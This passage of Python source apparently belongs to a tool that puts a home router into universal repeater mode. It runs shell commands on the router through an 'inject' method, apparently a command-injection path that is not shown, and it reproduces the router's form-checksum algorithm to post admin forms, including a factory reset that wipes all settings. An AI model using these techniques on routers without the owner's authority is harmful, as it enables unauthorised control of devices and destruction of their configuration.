        # WLAN1 (2.4 GHz) index 0 is the authoritative local AP SSID.
        raw_ssid = self.inject(
            "mib get WLAN1_MBSSIB_TBL.0.ssid",
            "read local AP SSID (MIB idx 0)",
            log_output=False,
        )
        local_ssid = extract_value(raw_ssid)
        if not local_ssid or local_ssid.lower() in ("ssid", "wlan1_mbssib_tbl.0:"):
            raise RuntimeError(
                "Could not read the 2.4 GHz local AP SSID from MIB "
                f"(WLAN1_MBSSIB_TBL.0.ssid returned {raw_ssid[:120]!r})"
            )
        self.log(f"  Local AP SSID (MIB idx 0): {local_ssid}")

        fields = [
            ("band", "10"),
            ("mode", "0"),
            ("ssid", local_ssid),
            ("chanwid", "1"),
            ("ctlband", "0"),
            ("chan", "0"),
            ("txpower", "0"),
            ("wl_limitstanum", "1"),
            ("wl_stanum", "32"),
            ("repeaterEnabled", "ON"),
            ("regdomain_demo", "1"),
            ("submit-url", "/admin/wlbasic.asp"),
            ("save", "Apply Changes"),
            ("basicrates", "0"),
            ("operrates", "0"),
            ("wlan_idx", "1"),
            ("Band2G5GSupport", "1"),
            ("wlanBand2G5GSelect", "0"),
            ("dfs_enable", "0"),
        ]
        serial = ""
        for name, value in fields:
            enc_name = name.replace("[", "%5B").replace("]", "%5D")
            serial += f"{enc_name}={js_encode_url_component(value)}&"
        flag = self._post_security_flag(serial)
        post_body = serial + "postSecurityFlag=" + flag
        self.log(
            f"  POST /boaform/admin/formWlanSetup ({len(post_body)} bytes, checksum {flag})"
        )
        try:
            st, hd, data = self._raw_post(
                "/boaform/admin/formWlanSetup",
                post_body,
                referer="/admin/wlbasic.asp",
                timeout=25,
            )
            self.log(f"  Form response: HTTP {st} ({len(data)} bytes)")
        except Exception as exc:
            # Expected: the router restarts the radio and drops the connection.
            self.log(f"  Connection dropped during radio restart: {exc!r}")

        self.log("  Waiting for the router web interface to come back ...")
        time.sleep(2)
        self._wait_for_router(timeout=90)
        self.login_after_restart(timeout=330)
        rep = extract_value(
            self.inject("mib get REPEATER_ENABLED2", "verify REPEATER_ENABLED2")
        )
        if rep != "1":
            raise RuntimeError(
                f"Universal repeater mode not enabled: REPEATER_ENABLED2={rep!r} (expected 1)"
            )
        self.log("  Universal repeater mode enabled (REPEATER_ENABLED2=1)")

    def wait_for_uplink_association(self, timeout=120):
        """Wait until wlan1-vxd is up, associated in 3-address mode and bridged.

        Success requires: interface UP/RUNNING, sta_info active, in br0,
        a4_enable=00 00 00 00 and a ping to the upstream gateway succeeding.
        """
        lan_ip, lan_mask = self._read_lan_config()
        gateway = main_router_ip_for(lan_ip, lan_mask)
        self.log(
            f"Waiting for wlan1-vxd uplink association (timeout {timeout}s, "
            f"upstream gateway {gateway}) ..."
        )
        cmd = (
            "(ifconfig wlan1-vxd 2>&1; echo __STA__; "
            "head -4 /proc/wlan1-vxd/sta_info 2>&1; echo __BR__; brctl show 2>&1; "
            f"echo __PING__; ping -c 1 -W 2 {gateway} 2>&1; "
            "echo __A4__; iwpriv wlan1-vxd get_mib a4_enable 2>&1)"
        )
        deadline = time.time() + timeout
        forced = False
        not_ok_polls = 0
        last = None
        while time.time() < deadline:
            link = parse_link(self.inject(cmd, "uplink status", log_output=False))
            a4_ok = len(link["a4_bytes"]) >= 4 and all(
                b == "00" for b in link["a4_bytes"][:4]
            )
            ok = (
                link["up"] and link["active"] and link["in_bridge"]
                and link["ping"] and a4_ok
            )
            self.log(
                "  uplink poll: up=%d associated=%d br0=%d ping=%d a4=%s"
                % (
                    int(link["up"]), int(link["active"]), int(link["in_bridge"]),
                    int(link["ping"]),
                    "OFF" if a4_ok else (" ".join(link["a4_bytes"]) or "--"),
                )
            )
            if ok:
                self.log(
                    "  Uplink is UP, associated in 3-address mode, bridged in br0 "
                    "and reaches the upstream gateway"
                )
                return link
            last = link
            # If the station associated while a4_enable was still 1, its data
            # path can be dead (associated, in br0, but no traffic).  Force one
            # re-association so it rejoins with a4_enable=0.
            if link["active"] and not link["ping"] and not forced and not_ok_polls >= 2:
                self.inject("iwpriv wlan1-vxd set_mib a4_enable=0", "a4_enable=0", log_output=False)
                self.inject(
                    "iwpriv wlan1-vxd vxd_disassoc",
                    "force re-association (vxd_disassoc)",
                )
                self.log("  Data path dead while associated - forced one re-association")
                forced = True
            not_ok_polls += 1
            time.sleep(3)
        if last is not None:
            raise RuntimeError(
                f"Uplink did not become ready within {timeout}s "
                f"(up={last['up']}, associated={last['active']}, "
                f"in_br0={last['in_bridge']}, ping={last['ping']}, "
                f"a4={' '.join(last['a4_bytes']) or '--'})"
            )
        raise RuntimeError(f"Uplink did not become ready within {timeout}s")

    def commit(self):
        self.log("Committing settings to router flash ...")
        self.inject("mib commit cs", "mib commit cs")
        self.log("  Settings committed")

    # ---------------------------------------------------------------- factory reset
    @staticmethod
    def _post_security_flag(input_str: str) -> str:
        """Compute the 16-bit folded complement checksum used by postTableEncrypt.

        Same algorithm as the router's common.js postTableEncrypt:
        fold 32-bit chunks into 16-bit, one's complement.
        """
        csum = 0
        i = 0
        n = len(input_str)
        while i < n:
            if i + 4 > n:
                if i < n:
                    csum += ord(input_str[i]) << 24
                if i + 1 < n:
                    csum += ord(input_str[i + 1]) << 16
                if i + 2 < n:
                    csum += ord(input_str[i + 2]) << 8
                break
            csum += (
                (ord(input_str[i]) << 24)
                + (ord(input_str[i + 1]) << 16)
                + (ord(input_str[i + 2]) << 8)
                + ord(input_str[i + 3])
            )
            i += 4
        csum = (csum & 0xFFFF) + (csum >> 16)
        csum &= 0xFFFF
        return str((~csum) & 0xFFFF)

    def factory_reset(self):
        """Reset the router to factory default settings.

        POST /boaform/formSaveConfig with name="reset" (the saveconf.asp
        factory reset form). Requires postSecurityFlag checksum.
        WARNING: This wipes all settings including admin credentials,
        Wi-Fi, DHCP, repeater patch. Router reboots to defaults.
        """
        self.log("Factory reset: resetting router to default settings ...")
        body = urllib.parse.urlencode({
            "reset": "Reset",
            "submit-url": "/saveconf.asp",
        })
        # postSecurityFlag is checksum of "<body>&"
        flag = self._post_security_flag(body + "&")
        post_body = body + "&postSecurityFlag=" + flag
        try:
            st, hd, data = self._raw_post(
                "/boaform/admin/formSaveConfig",
                post_body,
                referer="/saveconf.asp",
                retries=0,
            )
        except OSError as exc:
            err = getattr(exc, "winerror", None) or getattr(exc, "errno", None)
            if err in (10049, 99) and self._recover_source_ip(exc):
                # Source address disappeared before the request could be sent;
                # safe to send once more from the refreshed address.
                try:
                    st, hd, data = self._raw_post(
                        "/boaform/admin/formSaveConfig",
                        post_body,
                        referer="/saveconf.asp",
                        retries=0,
                    )
                except Exception as exc2:
                    exc = exc2
                else:
                    exc = None
            if exc is not None:
                if isinstance(exc, ConnectionRefusedError):
                    raise RuntimeError(
                        f"Factory reset was not sent: connection refused ({exc!r})"
                    ) from exc
                if isinstance(exc, TimeoutError):
                    # The handler resets and reboots immediately; the reply
                    # often never arrives.  The request was sent.
                    self.log(
                        f"  Connection timed out after sending reset ({exc!r}); "
                        "the reset request was sent - treating as accepted."
                    )
                    return True
                if isinstance(exc, (ConnectionError, BrokenPipeError)):
                    self.log(
                        f"  Connection closed while resetting ({exc!r}); "
                        "the reset request was sent - treating as accepted."
                    )
                    return True
                raise
        except http.client.HTTPException as exc:
            # e.g. BadStatusLine("<html>") - the reset handler writes raw HTML
            # or drops the connection while rebooting.  Request already sent.
            self.log(
                f"  Router closed/answered non-HTTP while resetting ({exc!r}); "
                "the reset request was sent - treating as accepted."
            )
            return True
        txt = data.decode("utf-8", "replace")
        self.log(f"  Factory reset HTTP {st}, len {len(txt)}")
        if "reset" in txt.lower() or st in (200, 301, 302):
            self.log("  Factory reset request sent - router will reboot to defaults.")
            return True
        raise RuntimeError(
            f"Unexpected factory reset response: HTTP {st} - {txt[:200]}"
        )


def main():
    app = RepeaterTool()
    app.mainloop()


if __name__ == "__main__":
    main()
